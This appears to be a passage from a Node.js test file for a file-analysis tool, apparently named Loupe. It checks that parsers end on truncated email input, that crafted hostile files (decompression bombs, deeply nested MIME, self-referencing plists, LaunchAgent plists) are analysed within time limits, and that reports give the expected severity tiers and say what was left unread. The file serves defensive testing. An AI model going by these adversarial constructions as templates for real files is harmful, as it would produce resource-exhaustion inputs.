    const r = run(ctx, `({ empty: EmlRenderer._emptyBody(body, cte), bytes: new EmlRenderer()._decodeBodyBinary(body, cte).length })`, { body, cte });
    assert.equal(r.empty, r.bytes === 0, JSON.stringify([body, cte, r]));
  }
});

test('eml: cut at every byte, the walk ends', () => {
  const ctx = emlCtx();
  const leaf = 'Content-Type: application/octet-stream; name="a.bin"\r\nContent-Disposition: attachment; filename="a.bin"\r\nContent-Transfer-Encoding: base64\r\n\r\nQUJD\r\n';
  const whole = B.emlMimeDepthClean(5, leaf);
  for (let n = 0; n <= whole.length; n++) emlParse(ctx, whole.subarray(0, n));
});

// ── The Node build: each report says what was not read ───────────────────────

const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');
let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-reader-counts-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60_000, memoryMb: 1024 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

async function report(bytes, name) {
  const file = path.join(tmp, name);
  fs.writeFileSync(file, bytes);
  try {
    const t0 = Date.now();
    const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots, refresh: true });
    const ms = Date.now() - t0;
    const said = [];
    const walk = (n) => {
      for (const d of n.detections || []) if (d.category === 'incomplete') said.push(`${d.severity} ${d.text || d.label || ''}`);
      (n.children || []).forEach(walk);
    };
    walk(entry.report.root);
    return { ms, tier: entry.report.root.severity, said: said.join('\n') };
  } finally {
    fs.rmSync(file, { force: true });
  }
}

test('Node build: the hostile cases report in seconds and say what was not read', async () => {
  const cases = [
    ['settings.reg', B.regKeys(100_000), /info .*the registry file was listed only in part.*98,000 more keys not listed/],
    ['Info.plist', B.bplistArrayLying(100), /medium .*the property list is damaged: part of it was not read/],
    ['shared.plist', B.bplistSharedRefs(30), /info .*the property list was read only in part.*named again by reference/],
    // Its walk would take minutes: it stops at its clock (what that says
    // is tested with a clock of the test's own, above).
    ['message.eml', B.emlMimeDepth(100_000), null],
    ['attachments.eml', B.emlAttachments(100_000), /info .*the attachments were listed only in part.*98,000 more were not listed or analysed/],
    ['holder.zip', B.zipStored([['Info.plist', B.bplistSharedRefs(30)]]), /info .*the property list was read only in part/],
    ['slides.ppt', B.pptBackwardsRecord(), null],
  ];
  for (const [name, bytes, said] of cases) {
    const r = await report(bytes, name);
    assert.ok(r.ms < 60_000, `${name}: ${r.ms} ms`);
    if (said) assert.match(r.said, said, `${name}: ${r.said}`);
  }
});

test('Node build: a cap on what is listed never lowers the tier; damage and stops are said', async () => {
  const datakey = B.bplistDataKey(65536, 3000);
  const cases = [
    // [name, bytes, tier, what the report says was not read (or null)]
    ['after-2000.eml', B.emlCapThenProgram(2_000, 'update.exe'), 'high', /info .*1 more was not listed or analysed, but each was checked/],
    ['after-2000-tnef.eml', B.emlCapThenProgram(2_000, 'update.exe', 'tnef'), 'high', /info .*1 more was not listed or analysed, but each was checked/],
    ['after-10000-parts.eml', B.emlCapThenProgram(10_000, 'update.exe', 'parts'), 'high', null],
    ['empty-then-zip.eml', B.emlEmptyThen(2_000, [B.emlAtt('photos.zip', ZIP)], true), 'critical', null],
    ['tnef-past-cap.eml', B.emlTextAttsThen(2_000, [B.emlAtt('winmail.dat', B.tnefNaming('payload.exe'), 'application/ms-tnef')]), 'medium', /info .*1 more was not listed or analysed/],
    ['deep-40.eml', B.emlMimeDepthClean(40, B.emlAtt('update.exe', 'MZ')), 'high', null],
    ['repeats-then-env.plist', B.bplistRepeatsThenEnv(400, 300), 'critical', null],
    ['agent-refs3.plist', B.bplistLaunchAgent(3, 1), 'critical', null],
    ['agent-refs5.plist', B.bplistLaunchAgent(5, 1), 'critical', null],
    ['agent-refs7.plist', B.bplistLaunchAgent(7, 1), 'critical', null],
    ['agent-offsets6.plist', B.bplistLaunchAgent(1, 6), 'critical', null],
    ['agent-top.plist', B.bplistLaunchAgent(1, 1, { top: 10 }), 'medium', /medium .*its top object is number 10/],
    ['agent-none.plist', B.bplistLaunchAgent(1, 1, { count: 0 }), 'medium', /medium .*it holds no objects/],
    ['bad-refs.plist', B.bplistBadRefs(100_000), 'medium', /medium .*100,000 references name objects past the 2 of its offset table/],
    ['datakey.plist', datakey, 'low', null],
    ['datakey.zip', B.zipStored([['prefs.plist', datakey]]), 'low', null],
    ['datakey.eml', B.emlAttaching('prefs.plist', datakey), 'low', null],
    ['bomb.ppt', B.pptZlibBomb(5, 40, true), 'medium', /medium .*embedded objects of the presentation were not read/],
    ['zeros.ppt', B.pptZlibBomb(5, 40), 'low', null],
    ['past-stream.ppt', B.pptRecordPastStream(), 'low', /info .*a record runs past the end of its PowerPoint Document stream/],
  ];
  for (const [name, bytes, tier, said] of cases) {
    const r = await report(bytes, name);
    assert.ok(r.ms < 10_000, `${name}: ${r.ms} ms`);
    assert.equal(r.tier, tier, `${name}: ${r.tier} (${r.said})`);
    if (said) assert.match(r.said, said, `${name}: ${r.said}`);
  }
});
